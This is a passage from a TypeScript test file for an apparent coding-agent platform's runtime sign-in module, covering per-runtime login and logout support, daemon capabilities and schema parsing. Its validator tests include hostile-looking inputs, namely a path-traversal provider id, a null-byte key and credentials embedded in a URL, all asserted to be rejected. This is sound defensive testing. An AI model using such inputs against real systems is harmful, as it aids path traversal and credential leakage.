import assert from "node:assert/strict";
import { describe, it } from "vitest";

import {
  DAEMON_CAPABILITY_RUNTIME_AUTH,
  DAEMON_CAPABILITY_RUNTIME_AUTH_ANTIGRAVITY,
  DAEMON_CAPABILITY_RUNTIME_AUTH_ANTIGRAVITY_LOGOUT,
  DAEMON_CAPABILITY_RUNTIME_AUTH_GROK,
  DAEMON_CAPABILITY_RUNTIME_AUTH_MINIMAX_CODE,
  DAEMON_CAPABILITY_RUNTIME_AUTH_MUSE,
  DAEMON_CAPABILITY_RUNTIME_AUTH_OPENCODE,
  DAEMON_CAPABILITY_RUNTIME_AUTH_PI,
  DAEMON_CAPABILITY_RUNTIME_AUTH_QWEN_PROVIDER,
  DAEMON_CAPABILITY_RUNTIME_AUTH_V2,
  runtimeAuthLogoutNeedsCapability,
  runtimeAuthLogoutRuntimesOfComputer,
  runtimeAuthRuntimesOfComputer,
  sharedCredentialsAuthRuntime,
} from "./index";
import {
  PI_GOOGLE_AI_ULTRA_PROVIDER_ID,
  RUNTIME_AUTH_LOGIN_FAILURE_REASONS,
  RUNTIME_AUTH_LOGIN_INFO_MAX_LENGTH,
  RUNTIME_AUTH_LOGIN_REGIONS,
  RUNTIME_AUTH_LOGIN_REGION_CHOICES,
  RUNTIME_AUTH_LOGIN_REGION_DEFAULT,
  RUNTIME_AUTH_PASTED_CODE_MAX_LENGTH,
  RUNTIME_AUTH_PROVIDER_API_KEY_MAX_LENGTH,
  RUNTIME_AUTH_RUNTIMES,
  isOpencodeLiteralApiKey,
  isPiLiteralApiKey,
  isRuntimeAuthPastedCode,
  mergeRuntimeAuthLastAccounts,
  parseRuntimeAuthProviderConnectInput,
  runtimeAuthChoosesOAuthMethod,
  runtimeAuthLastAccountsRecordSchema,
  runtimeAuthLoginRegionFits,
  runtimeAuthLoginEventSchema,
  runtimeAuthLoginResultSchema,
  runtimeAuthLogoutResultSchema,
  runtimeAuthOAuthMethodLabelSchema,
  runtimeAuthOAuthMethodFits,
  runtimeAuthProviderConnectFits,
  runtimeAuthProviderIdFits,
  runtimeAuthProviderSchema,
  runtimeAuthSignsInPerProvider,
  runtimeAuthProviderConnectResultSchema,
  runtimeAuthProvidersResultSchema,
  runtimeAuthRuntimeFor,
  runtimeAuthStatusOnly,
  runtimeAuthStatusReportSchema,
  runtimeAuthSupports,
  stripRuntimeAuthLastAccounts,
} from "./runtimeAuth";

describe("runtime auth runtimes", () => {
  it("maps Raft runtime ids to the runtime whose sign-in they use", () => {
    assert.equal(runtimeAuthRuntimeFor("claude"), "claude");
    assert.equal(runtimeAuthRuntimeFor("codex"), "codex");
    assert.equal(runtimeAuthRuntimeFor("kimi-sdk"), "kimi", "Kimi Code signs in through OAR's kimi");
    assert.equal(runtimeAuthRuntimeFor("qoder"), "qoder");
    assert.equal(runtimeAuthRuntimeFor("qwen"), "qwen");
    assert.equal(runtimeAuthRuntimeFor("antigravity"), "antigravity", "Antigravity signs in through OAR's antigravity (agy)");
    assert.equal(runtimeAuthRuntimeFor("pi"), "pi", "the standalone Pi runtime signs in on the Computer's Pi sign-ins");
    assert.equal(runtimeAuthRuntimeFor("grok"), "grok", "Grok Build, on either host, runs the grok CLI on the Computer's own sign-in");
    assert.equal(runtimeAuthRuntimeFor("opencode"), "opencode", "OpenCode runs on the Computer's own OpenCode sign-ins");
    // The deprecated Kimi CLI runs on ~/.kimi, which OAR's kimi sign-in does not touch.
    // Built-in Pi runs on a per-agent, isolated agent dir: a Computer sign-in never reaches it.
    for (const other of ["kimi", "cursor", "builtin", "constructor", ""]) {
      assert.equal(runtimeAuthRuntimeFor(other), null, other);
    }
  });

  it("offers Qoder a sign-in but no sign-out, Qwen Code a provider key only; every other runtime both (Antigravity's sign-out since OAR 0.98)", () => {
    const withAction = (action: Parameters<typeof runtimeAuthSupports>[1]) => RUNTIME_AUTH_RUNTIMES.filter((runtime) => runtimeAuthSupports(runtime, action));
    assert.deepEqual(withAction("login"), ["claude", "codex", "kimi", "qoder", "antigravity", "pi", "grok", "opencode", "muse", "minimax-code"]);
    assert.deepEqual(withAction("logout"), ["claude", "codex", "kimi", "antigravity", "pi", "grok", "opencode", "muse"]);
    assert.deepEqual(withAction("connect_provider"), ["qwen", "pi", "opencode"]);
  });

  it("gives DeepSeek Harness no action at all: its card is status and Install only, on its own Raft runtime", () => {
    assert.deepEqual(RUNTIME_AUTH_RUNTIMES.filter(runtimeAuthStatusOnly), ["dsh", "bottega", "devin"]);
    assert.equal(runtimeAuthRuntimeFor("dsh"), "dsh");
    assert.ok(runtimeAuthLoginRegionFits("dsh", undefined));
    assert.equal(runtimeAuthSignsInPerProvider("dsh"), false);
    // A server that knows it keeps its status; one from before it drops the key and keeps the rest.
    const parsed = runtimeAuthStatusReportSchema.parse({ collectedAt: "2026-11-19T10:00:00.000Z", runtimes: { dsh: { kind: "unknown" } }, installable: ["dsh"] });
    assert.deepEqual(parsed.runtimes.dsh, { kind: "unknown" });
    assert.deepEqual(parsed.installable, ["dsh"]);
  });

  it("gives Devin CLI no web login action: status-only (native authStatus) and Install, on its own Raft runtime", () => {
    assert.equal(runtimeAuthRuntimeFor("devin"), "devin");
    assert.ok(runtimeAuthStatusOnly("devin"));
    for (const action of ["login", "logout", "connect_provider"] as const) assert.equal(runtimeAuthSupports("devin", action), false, action);
    assert.ok(runtimeAuthLoginRegionFits("devin", undefined));
    assert.equal(runtimeAuthSignsInPerProvider("devin"), false);
    const parsed = runtimeAuthStatusReportSchema.parse({
      collectedAt: "2026-12-10T08:00:00.000Z",
      runtimes: { devin: { kind: "logged_in", account: { methodLabel: "Devin", planLabel: "Pro" } } },
      installable: ["devin"],
    });
    assert.deepEqual(parsed.runtimes.devin, { kind: "logged_in", account: { methodLabel: "Devin", planLabel: "Pro" } });
    assert.deepEqual(parsed.installable, ["devin"]);
  });

  it("gives MiniMax Code a web sign-in (device code, Global or China) but no sign-out, on its own Raft runtime", () => {
    assert.equal(runtimeAuthRuntimeFor("minimax-code"), "minimax-code");
    assert.equal(runtimeAuthStatusOnly("minimax-code"), false);
    assert.equal(runtimeAuthSupports("minimax-code", "login"), true);
    assert.equal(runtimeAuthSupports("minimax-code", "logout"), false);
    assert.equal(runtimeAuthSupports("minimax-code", "connect_provider"), false);
    assert.equal(runtimeAuthSignsInPerProvider("minimax-code"), false);
    // OAR has no status query for it: a Computer reports `unknown` once it is installed.
    const parsed = runtimeAuthStatusReportSchema.parse({
      collectedAt: "2026-12-12T08:00:00.000Z",
      runtimes: { "minimax-code": { kind: "unknown" } },
      installable: ["minimax-code"],
    });
    assert.deepEqual(parsed.runtimes["minimax-code"], { kind: "unknown" });
    assert.deepEqual(parsed.installable, ["minimax-code"]);
  });

  it("gives Bottega no action either: status and Install only, on its own Raft runtime", () => {
    assert.equal(runtimeAuthRuntimeFor("bottega"), "bottega");
    assert.ok(runtimeAuthStatusOnly("bottega"));
    for (const action of ["login", "logout", "connect_provider"] as const) assert.equal(runtimeAuthSupports("bottega", action), false, action);
    assert.ok(runtimeAuthLoginRegionFits("bottega", undefined));
    assert.equal(runtimeAuthSignsInPerProvider("bottega"), false);
    const parsed = runtimeAuthStatusReportSchema.parse({
      collectedAt: "2026-11-30T10:00:00.000Z",
      runtimes: { bottega: { kind: "unavailable", reason: "not_installed" } },
      installable: ["bottega"],
    });
    assert.deepEqual(parsed.runtimes.bottega, { kind: "unavailable", reason: "not_installed" });
    assert.deepEqual(parsed.installable, ["bottega"]);
  });

  it("signs Pi and OpenCode in per provider, and only them: a provider id is required there and refused elsewhere", () => {
    assert.deepEqual(RUNTIME_AUTH_RUNTIMES.filter(runtimeAuthSignsInPerProvider), ["pi", "opencode"]);
    assert.ok(runtimeAuthProviderIdFits("pi", "anthropic"));
    assert.ok(runtimeAuthProviderIdFits("pi", "openai-codex"));
    assert.ok(runtimeAuthProviderIdFits("opencode", "github-copilot"));
    for (const bad of [undefined, null, "", "-x", "a b", "x".repeat(65), 7]) {
      assert.equal(runtimeAuthProviderIdFits("pi", bad), false, String(bad));
      assert.equal(runtimeAuthProviderIdFits("opencode", bad), false, String(bad));
    }
    for (const runtime of RUNTIME_AUTH_RUNTIMES.filter((runtime) => !runtimeAuthSignsInPerProvider(runtime))) {
      assert.ok(runtimeAuthProviderIdFits(runtime, undefined), runtime);
      assert.equal(runtimeAuthProviderIdFits(runtime, "anthropic"), false, runtime);
    }
  });

  it("reads the runtimes a Computer signs in from its capabilities", () => {
    const auth = DAEMON_CAPABILITY_RUNTIME_AUTH;
    const v2 = DAEMON_CAPABILITY_RUNTIME_AUTH_V2;
    const qwen = DAEMON_CAPABILITY_RUNTIME_AUTH_QWEN_PROVIDER;
    const agy = DAEMON_CAPABILITY_RUNTIME_AUTH_ANTIGRAVITY;
    const pi = DAEMON_CAPABILITY_RUNTIME_AUTH_PI;
    const grok = DAEMON_CAPABILITY_RUNTIME_AUTH_GROK;
    assert.deepEqual(runtimeAuthRuntimesOfComputer([]), ["claude", "codex"], "every supported Computer signs in the V1 runtimes");
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth]), ["claude", "codex"]);
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, agy]), ["claude", "codex"], "Antigravity needs V2 too");
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2]), ["claude", "codex", "kimi", "qoder"], "a Computer from before Qwen Code drops its requests");
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, qwen]), ["claude", "codex", "kimi", "qoder", "qwen"], "a Computer from before Antigravity drops its login");
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, agy]), ["claude", "codex", "kimi", "qoder", "antigravity"]);
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, qwen, agy]), ["claude", "codex", "kimi", "qoder", "qwen", "antigravity"], "a Computer from before Pi drops its requests");
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, pi]), ["claude", "codex", "kimi", "qoder", "pi"]);
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, pi]), ["claude", "codex"], "Pi needs V2 too");
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, qwen, agy, pi]), ["claude", "codex", "kimi", "qoder", "qwen", "antigravity", "pi"], "a Computer from before Grok's sign-in (OAR 0.98) drops its requests");
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, grok]), ["claude", "codex", "kimi", "qoder", "grok"]);
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, grok]), ["claude", "codex"], "Grok needs V2 too");
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, qwen, agy, pi, grok]).includes("opencode"), false, "a Computer from before OpenCode's sign-in (OAR 0.99) drops its requests");
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, DAEMON_CAPABILITY_RUNTIME_AUTH_OPENCODE]), ["claude", "codex", "kimi", "qoder", "opencode"]);
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, DAEMON_CAPABILITY_RUNTIME_AUTH_OPENCODE]), ["claude", "codex"], "OpenCode needs V2 too");
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, DAEMON_CAPABILITY_RUNTIME_AUTH_MUSE]), ["claude", "codex", "kimi", "qoder", "muse"]);
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, DAEMON_CAPABILITY_RUNTIME_AUTH_MUSE]), ["claude", "codex"], "Muse needs V2 too");
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, DAEMON_CAPABILITY_RUNTIME_AUTH_MINIMAX_CODE]), ["claude", "codex", "kimi", "qoder", "minimax-code"]);
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, DAEMON_CAPABILITY_RUNTIME_AUTH_MUSE]).includes("minimax-code"), false, "a Computer from before MiniMax Code's sign-in drops its requests");
    // DeepSeek Harness and Bottega have nothing for the server to send (no sign-in), so no capability names them.
    assert.deepEqual(runtimeAuthRuntimesOfComputer([auth, v2, qwen, agy, pi, grok, DAEMON_CAPABILITY_RUNTIME_AUTH_OPENCODE, DAEMON_CAPABILITY_RUNTIME_AUTH_MUSE, DAEMON_CAPABILITY_RUNTIME_AUTH_MINIMAX_CODE]), RUNTIME_AUTH_RUNTIMES.filter((runtime) => !runtimeAuthStatusOnly(runtime)));
    assert.equal(runtimeAuthRuntimesOfComputer([auth, v2, qwen]), runtimeAuthRuntimesOfComputer([qwen, v2, auth]), "the same capabilities give the same array");
    assert.equal(runtimeAuthRuntimesOfComputer([auth, v2, pi, qwen]), runtimeAuthRuntimesOfComputer([qwen, pi, v2, auth]));
  });

  it("signs Antigravity out only on a Computer whose daemon runs its logout (an OAR 0.97 daemon would answer unsupported)", () => {
    const auth = DAEMON_CAPABILITY_RUNTIME_AUTH;
    const v2 = DAEMON_CAPABILITY_RUNTIME_AUTH_V2;
    const qwen = DAEMON_CAPABILITY_RUNTIME_AUTH_QWEN_PROVIDER;
    const agy = DAEMON_CAPABILITY_RUNTIME_AUTH_ANTIGRAVITY;
    const agyLogout = DAEMON_CAPABILITY_RUNTIME_AUTH_ANTIGRAVITY_LOGOUT;
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([]), ["claude", "codex"]);
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([auth, agyLogout]), ["claude", "codex"]);
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([auth, v2, qwen]), ["claude", "codex", "kimi"], "no sign-out for Qoder or Qwen Code");
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([auth, v2, qwen, agy]), ["claude", "codex", "kimi"], "signs Antigravity in, but cannot log it out");
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([auth, v2, agyLogout]), ["claude", "codex", "kimi"], "no logout without its sign-in");
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([auth, v2, qwen, agy, agyLogout]), ["claude", "codex", "kimi", "antigravity"]);
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([auth, v2, DAEMON_CAPABILITY_RUNTIME_AUTH_PI]), ["claude", "codex", "kimi", "pi"], "Pi's sign-out comes with its sign-in");
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([auth, v2, DAEMON_CAPABILITY_RUNTIME_AUTH_GROK]), ["claude", "codex", "kimi", "grok"], "Grok's sign-out comes with its sign-in");
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([auth, v2, DAEMON_CAPABILITY_RUNTIME_AUTH_OPENCODE]), ["claude", "codex", "kimi", "opencode"], "OpenCode's sign-out comes with its sign-in");
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([auth, v2, DAEMON_CAPABILITY_RUNTIME_AUTH_MUSE]), ["claude", "codex", "kimi", "muse"], "Muse's sign-out comes with its sign-in");
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([auth, v2, DAEMON_CAPABILITY_RUNTIME_AUTH_MINIMAX_CODE]), ["claude", "codex", "kimi"], "MiniMax Code has no sign-out");
    assert.deepEqual(runtimeAuthLogoutRuntimesOfComputer([auth, v2, qwen, agy, agyLogout]).includes("grok"), false, "an OAR 0.98 Computer is never sent a Grok sign-out");
    assert.deepEqual(RUNTIME_AUTH_RUNTIMES.filter(runtimeAuthLogoutNeedsCapability), ["antigravity"]);
  });
});

describe("runtime auth login regions", () => {
  it("asks for a region before Kimi's and MiniMax Code's logins only; MiniMax Code preselects Global, Kimi nothing", () => {
    assert.deepEqual(RUNTIME_AUTH_RUNTIMES.filter((runtime) => RUNTIME_AUTH_LOGIN_REGION_CHOICES[runtime].length > 0), ["kimi", "minimax-code"]);
    assert.deepEqual(RUNTIME_AUTH_LOGIN_REGION_CHOICES.kimi, ["mainland-cn", "global"]);
    assert.deepEqual(RUNTIME_AUTH_LOGIN_REGION_CHOICES["minimax-code"], ["global", "mainland-cn"]);
    assert.deepEqual(RUNTIME_AUTH_LOGIN_REGION_DEFAULT, { "minimax-code": "global" });
    for (const [runtime, region] of Object.entries(RUNTIME_AUTH_LOGIN_REGION_DEFAULT)) {
      assert.ok(runtimeAuthLoginRegionFits(runtime as keyof typeof RUNTIME_AUTH_LOGIN_REGION_CHOICES, region), runtime);
    }
  });

  it("takes MiniMax Code's start with Global or China only", () => {
    assert.ok(runtimeAuthLoginRegionFits("minimax-code", "global"));
    assert.ok(runtimeAuthLoginRegionFits("minimax-code", "mainland-cn"));
    for (const region of [undefined, "cn", "auto"]) assert.equal(runtimeAuthLoginRegionFits("minimax-code", region), false, String(region));
  });

  it("takes Kimi's start with a chosen region only: no region, or one Kimi does not know, does not fit", () => {
    for (const region of RUNTIME_AUTH_LOGIN_REGIONS) assert.ok(runtimeAuthLoginRegionFits("kimi", region), region);
    for (const region of [undefined, null, "", "auto", "cn", "MAINLAND-CN", 1]) {
      assert.equal(runtimeAuthLoginRegionFits("kimi", region), false, String(region));
    }
  });

  it("refuses a region on every other runtime, and takes their starts as before", () => {
    for (const runtime of RUNTIME_AUTH_RUNTIMES.filter((runtime) => runtime !== "kimi" && runtime !== "minimax-code")) {
      assert.ok(runtimeAuthLoginRegionFits(runtime, undefined), runtime);
      assert.equal(runtimeAuthLoginRegionFits(runtime, "global"), false, runtime);
    }
  });
});

describe("runtimeAuthStatusReportSchema", () => {
  const collectedAt = "2026-10-29T10:00:00.000Z";

  it("reads Kimi, Qoder and Qwen Code beside Claude Code and Codex", () => {
    const runtimes = { claude: { kind: "logged_out" }, kimi: { kind: "logged_in" }, qoder: { kind: "unknown" }, qwen: { kind: "logged_in" } };
    assert.deepEqual(runtimeAuthStatusReportSchema.parse({ collectedAt, runtimes }).runtimes, runtimes);
  });

  it("reads Antigravity beside the others", () => {
    const runtimes = { codex: { kind: "logged_in" }, antigravity: { kind: "logged_out" } };
    assert.deepEqual(runtimeAuthStatusReportSchema.parse({ collectedAt, runtimes }).runtimes, runtimes);
  });

  it("reads Grok beside the others", () => {
    const runtimes = { claude: { kind: "logged_in" }, grok: { kind: "logged_in", account: { methodLabel: "grok.com" } } };
    assert.deepEqual(runtimeAuthStatusReportSchema.parse({ collectedAt, runtimes }).runtimes, runtimes);
  });

  it("reads Pi's stored providers, and nothing a key or token could be in", () => {
    const runtimes = {
      pi: {
        kind: "logged_in",
        providers: [
          { id: "anthropic", label: "Anthropic", method: "oauth", subscription: true },
          { id: "deepseek", label: "DeepSeek", method: "api_key" },
        ],
      },
    };
    assert.deepEqual(runtimeAuthStatusReportSchema.parse({ collectedAt, runtimes }).runtimes, runtimes);
    assert.equal(runtimeAuthStatusReportSchema.safeParse({
      collectedAt,
      runtimes: { pi: { kind: "logged_in", providers: [{ id: "deepseek", label: "DeepSeek", method: "api_key", key: "sk-1" }] } },
    }).success, false, "a provider row has no room for a key");
  });

  it("reads OpenCode's stored providers, with no subscription claim", () => {
    const runtimes = { opencode: { kind: "logged_in", providers: [{ id: "github-copilot", label: "GitHub Copilot", method: "oauth" }] } };
    assert.deepEqual(runtimeAuthStatusReportSchema.parse({ collectedAt, runtimes }).runtimes, runtimes);
    const v1 = { opencode: { kind: "unavailable", reason: "version_unsupported" } };
    assert.deepEqual(runtimeAuthStatusReportSchema.parse({ collectedAt, runtimes: v1 }).runtimes, v1);
  });

  it("drops a runtime it does not know instead of refusing the whole report", () => {
    const parsed = runtimeAuthStatusReportSchema.safeParse({
      collectedAt,
      runtimes: { codex: { kind: "logged_in" }, someFutureRuntime: { kind: "whatever" } },
    });
    assert.ok(parsed.success);
    assert.deepEqual(parsed.data.runtimes, { codex: { kind: "logged_in" } });
  });

  it("still refuses a known runtime's malformed status", () => {
    assert.equal(runtimeAuthStatusReportSchema.safeParse({ collectedAt, runtimes: { kimi: { kind: "signed_in" } } }).success, false);
  });

  it("reads logged_out.lastAccount, rejects unmasked emails or empty objects, and strips/merges by collectedAt", () => {
    const runtimes = {
      claude: { kind: "logged_out" as const, lastAccount: { maskedLabel: "a****@example.com" } },
      grok: { kind: "logged_out" as const, lastAccount: { displayName: "Ada" } },
      codex: { kind: "logged_out" as const },
    };
    const report = runtimeAuthStatusReportSchema.parse({ collectedAt, runtimes });
    assert.deepEqual(report.runtimes, runtimes);

    // Raw email without mask marker or empty lastAccount must be rejected.
    assert.equal(runtimeAuthStatusReportSchema.safeParse({
      collectedAt,
      runtimes: { claude: { kind: "logged_out", lastAccount: { maskedLabel: "ada@example.com" } } },
    }).success, false);
    assert.equal(runtimeAuthStatusReportSchema.safeParse({
      collectedAt,
      runtimes: { claude: { kind: "logged_out", lastAccount: {} } },
    }).success, false);

    // Strip for rolling-deploy storage, then merge back only when collectedAt matches and runtime stays logged_out.
    const { statusReport, lastAccounts } = stripRuntimeAuthLastAccounts(report);
    assert.deepEqual(statusReport.runtimes, {
      claude: { kind: "logged_out" },
      grok: { kind: "logged_out" },
      codex: { kind: "logged_out" },
    });
    assert.deepEqual(lastAccounts, {
      collectedAt,
      runtimes: {
        claude: { maskedLabel: "a****@example.com" },
        grok: { displayName: "Ada" },
      },
    });
    assert.deepEqual(mergeRuntimeAuthLastAccounts(statusReport, lastAccounts), report);
    assert.deepEqual(
      mergeRuntimeAuthLastAccounts(statusReport, { ...lastAccounts, collectedAt: "2026-10-29T09:00:00.000Z" }),
      statusReport,
      "stale collectedAt is ignored",
    );
    const loggedInNow = { collectedAt, runtimes: { claude: { kind: "logged_in" as const } } };
    assert.deepEqual(mergeRuntimeAuthLastAccounts(loggedInNow, lastAccounts), loggedInNow, "never attached to logged_in");

    // Stored record schema drops unknown runtimes and malformed entries without losing valid ones.
    const parsedRecord = runtimeAuthLastAccountsRecordSchema.parse({
      collectedAt,
      runtimes: {
        claude: { maskedLabel: "a****@example.com" },
        grok: { maskedLabel: "raw@example.com" },
        someFutureRuntime: { maskedLabel: "x****@example.com" },
      },
    });
    assert.deepEqual(parsedRecord, { collectedAt, runtimes: { claude: { maskedLabel: "a****@example.com" } } });
  });

  it("reads each runtime's update check, without a source, a path or a runtime it does not know", () => {
    const checkedAt = collectedAt;
    const updates = {
      antigravity: { kind: "ok", installed: "1.5.10", latest: "1.5.11", updateAvailable: true, checkedAt },
      claude: { kind: "ok", installed: "2.1.3", latest: "2.1.3", updateAvailable: false, checkedAt },
      grok: { kind: "unavailable", reason: "package_manager", checkedAt },
    };
    const parsed = runtimeAuthStatusReportSchema.parse({ collectedAt, runtimes: {}, updates: { ...updates, someFutureRuntime: { kind: "ok" } } });
    assert.deepEqual(parsed.updates, updates);
    // A reason this build does not know reads as a failed lookup rather than refusing the report.
    assert.deepEqual(
      runtimeAuthStatusReportSchema.parse({ collectedAt, runtimes: {}, updates: { codex: { kind: "unavailable", reason: "some_future_reason", checkedAt } } }).updates,
      { codex: { kind: "unavailable", reason: "lookup_failed", checkedAt } },
    );
    // A key this build does not know is stripped, so a source or detail is never stored or forwarded.
    const stripped = runtimeAuthStatusReportSchema.parse({
      collectedAt,
      runtimes: {},
      updates: {
        claude: { kind: "ok", installed: "1.5.10", latest: "1.5.11", updateAvailable: true, checkedAt, source: "https://example.com/latest" },
        codex: { kind: "unavailable", reason: "lookup_failed", checkedAt, detail: "ENOTFOUND /home/someone" },
      },
    });
    assert.deepEqual(stripped.updates, {
      claude: { kind: "ok", installed: "1.5.10", latest: "1.5.11", updateAvailable: true, checkedAt },
      codex: { kind: "unavailable", reason: "lookup_failed", checkedAt },
    });
    // An entry that does not parse is dropped on its own; the report and the other entries stand.
    const odd = runtimeAuthStatusReportSchema.safeParse({
      collectedAt,
      runtimes: { claude: { kind: "logged_in" } },
      updates: {
        claude: { kind: "ok", installed: "/home/someone/.local/bin/agy", latest: "1.5.11", updateAvailable: true, checkedAt },
        grok: { kind: "some_future_kind", checkedAt },
        qoder: "not an object",
        antigravity: updates.antigravity,
      },
    });
    assert.ok(odd.success);
    assert.deepEqual(odd.data.updates, { antigravity: updates.antigravity });
    assert.deepEqual(odd.data.runtimes, { claude: { kind: "logged_in" } });
  });
});

describe("Qwen Code provider connect", () => {
  const KEY = "sk-live-0123456789abcdef";

  it("takes a provider, a key and, where the provider needs them, an endpoint and a model", () => {
    assert.deepEqual(parseRuntimeAuthProviderConnectInput({ providerId: "deepseek", apiKey: ` ${KEY}\n` }), {
      ok: true,
      input: { providerId: "deepseek", apiKey: KEY },
    }, "a pasted key is trimmed");
    assert.deepEqual(parseRuntimeAuthProviderConnectInput({
      providerId: "custom-openai-compatible",
      apiKey: KEY,
      baseUrl: "http://127.0.0.1:11434/v1",
      modelIds: ["qwen3-coder"],
    }), {
      ok: true,
      input: { providerId: "custom-openai-compatible", apiKey: KEY, baseUrl: "http://127.0.0.1:11434/v1", modelIds: ["qwen3-coder"] },
    });
  });

  it("names the field that is wrong, never its value", () => {
    const field = (value: unknown) => {
      const parsed = parseRuntimeAuthProviderConnectInput(value);
      assert.ok(!JSON.stringify(parsed).includes(KEY), "the key is never echoed");
      return parsed.ok ? null : parsed.field;
    };
    assert.equal(field(null), "providerId");
    assert.equal(field({ providerId: "../etc", apiKey: KEY }), "providerId");
    assert.equal(field({ providerId: "deepseek" }), "apiKey");
    assert.equal(field({ providerId: "deepseek", apiKey: "   " }), "apiKey");
    assert.equal(field({ providerId: "deepseek", apiKey: `${KEY} ${KEY}` }), "apiKey");
    assert.equal(field({ providerId: "deepseek", apiKey: `${KEY}\u0000` }), "apiKey");
    assert.equal(field({ providerId: "deepseek", apiKey: "k".repeat(RUNTIME_AUTH_PROVIDER_API_KEY_MAX_LENGTH + 1) }), "apiKey");
    assert.equal(field({ providerId: "deepseek", apiKey: KEY, baseUrl: "ftp://example.com" }), "baseUrl");
    assert.equal(field({ providerId: "coding-plan", apiKey: KEY, baseUrl: "http://coding.dashscope.aliyuncs.com/v1" }), "baseUrl", "plain http only for a URL the person types");
    assert.equal(field({ providerId: "deepseek", apiKey: KEY, baseUrl: `https://user:${KEY}@example.com/v1` }), "baseUrl", "no credential rides in a URL");
    assert.equal(field({ providerId: "deepseek", apiKey: KEY, baseUrl: "not a url" }), "baseUrl");
    assert.equal(field({ providerId: "deepseek", apiKey: KEY, modelIds: [] }), "modelIds");
    assert.equal(field({ providerId: "deepseek", apiKey: KEY, modelIds: ["two words"] }), "modelIds");
  });

  it("relays a provider list with only what the choice needs, and every outcome of a connect", () => {
    const listed = runtimeAuthProvidersResultSchema.safeParse({
      kind: "listed",
      providers: [
        { id: "deepseek", label: "DeepSeek API Key", configured: true, endpoint: { kind: "fixed" }, needsModelIds: false },
        {
          id: "coding-plan",
          label: "Coding Plan",
          description: "For individual developers",
          group: { id: "alibaba", label: "Alibaba ModelStudio" },
          configured: false,
          endpoint: { kind: "choice", options: [{ id: "aliyun", label: "China (Beijing)", url: "https://coding.dashscope.aliyuncs.com/v1" }] },
          needsModelIds: false,
        },
        { id: "custom-openai-compatible", label: "Custom Provider", configured: false, endpoint: { kind: "custom", placeholder: "https://api.openai.com/v1" }, needsModelIds: true },
      ],
    });
    assert.ok(listed.success);
    // A provider's stored settings are not relayed: only whether there are any.
    assert.equal(runtimeAuthProvidersResultSchema.safeParse({
      kind: "listed",
      providers: [{ id: "deepseek", label: "DeepSeek", configured: true, existingConfig: { hasApiKey: true }, endpoint: { kind: "fixed" }, needsModelIds: false }],
    }).success, false);
    // A chosen endpoint is https: the URL comes from the runtime's own menu.
    assert.equal(runtimeAuthProvidersResultSchema.safeParse({
      kind: "listed",
      providers: [{ id: "x", label: "X", configured: false, endpoint: { kind: "choice", options: [{ id: "a", label: "A", url: "http://x.example" }] }, needsModelIds: false }],
    }).success, false);
    for (const result of [{ kind: "connected" }, { kind: "busy" }, { kind: "failed", reason: "timed_out" }, { kind: "failed", reason: "relay_failed" }, { kind: "unsupported", reason: "not_installed" }]) {
      assert.ok(runtimeAuthProviderConnectResultSchema.safeParse(result).success, result.kind);
    }
  });
});

describe("Antigravity agents and the Computer's shared sign-in", () => {
  it("run on the shared sign-in (a web login clears their hold; a provider limit is shared) unless GEMINI_HOME or HOME gives one its own", () => {
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "antigravity", model: "default" }), "antigravity");
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "antigravity", model: "default", envVars: { GEMINI_HOME: "/srv/agy" } }), null);
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "antigravity", model: "default", envVars: { HOME: "/srv/home" } }), null);
  });
});

describe("Grok agents and the Computer's shared sign-in", () => {
  it("run on the shared sign-in on either host unless GROK_HOME, HOME or an xAI API key gives one its own", () => {
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "grok", model: "default" }), "grok");
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "grok", model: "default", envVars: { GROK_HOME: "/srv/grok" } }), null);
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "grok", model: "default", envVars: { HOME: "/srv/home" } }), null);
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "grok", model: "default", envVars: { XAI_API_KEY: "xai-1" } }), null);
  });
});

describe("Kimi Code agents and the Computer's shared sign-in", () => {
  it("run on the shared sign-in unless KIMI_CODE_HOME, HOME, API key, model or OAuth-host overrides give one its own", () => {
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "kimi-sdk", model: "default" }), "kimi");
    for (const [key, value] of [
      ["KIMI_CODE_HOME", "/srv/kimi"],
      ["HOME", "/srv/home"],
      ["KIMI_API_KEY", "sk-kimi-1"],
      ["KIMI_MODEL_NAME", "custom-model"],
      ["KIMI_MODEL_API_KEY", "sk-model-1"],
      ["KIMI_CODE_BASE_URL", "https://api.kimi.example/coding/v1"],
      ["KIMI_CODE_OAUTH_HOST", "https://auth.kimi.example"],
      ["KIMI_OAUTH_HOST", "https://auth.kimi.example"],
    ] as const) {
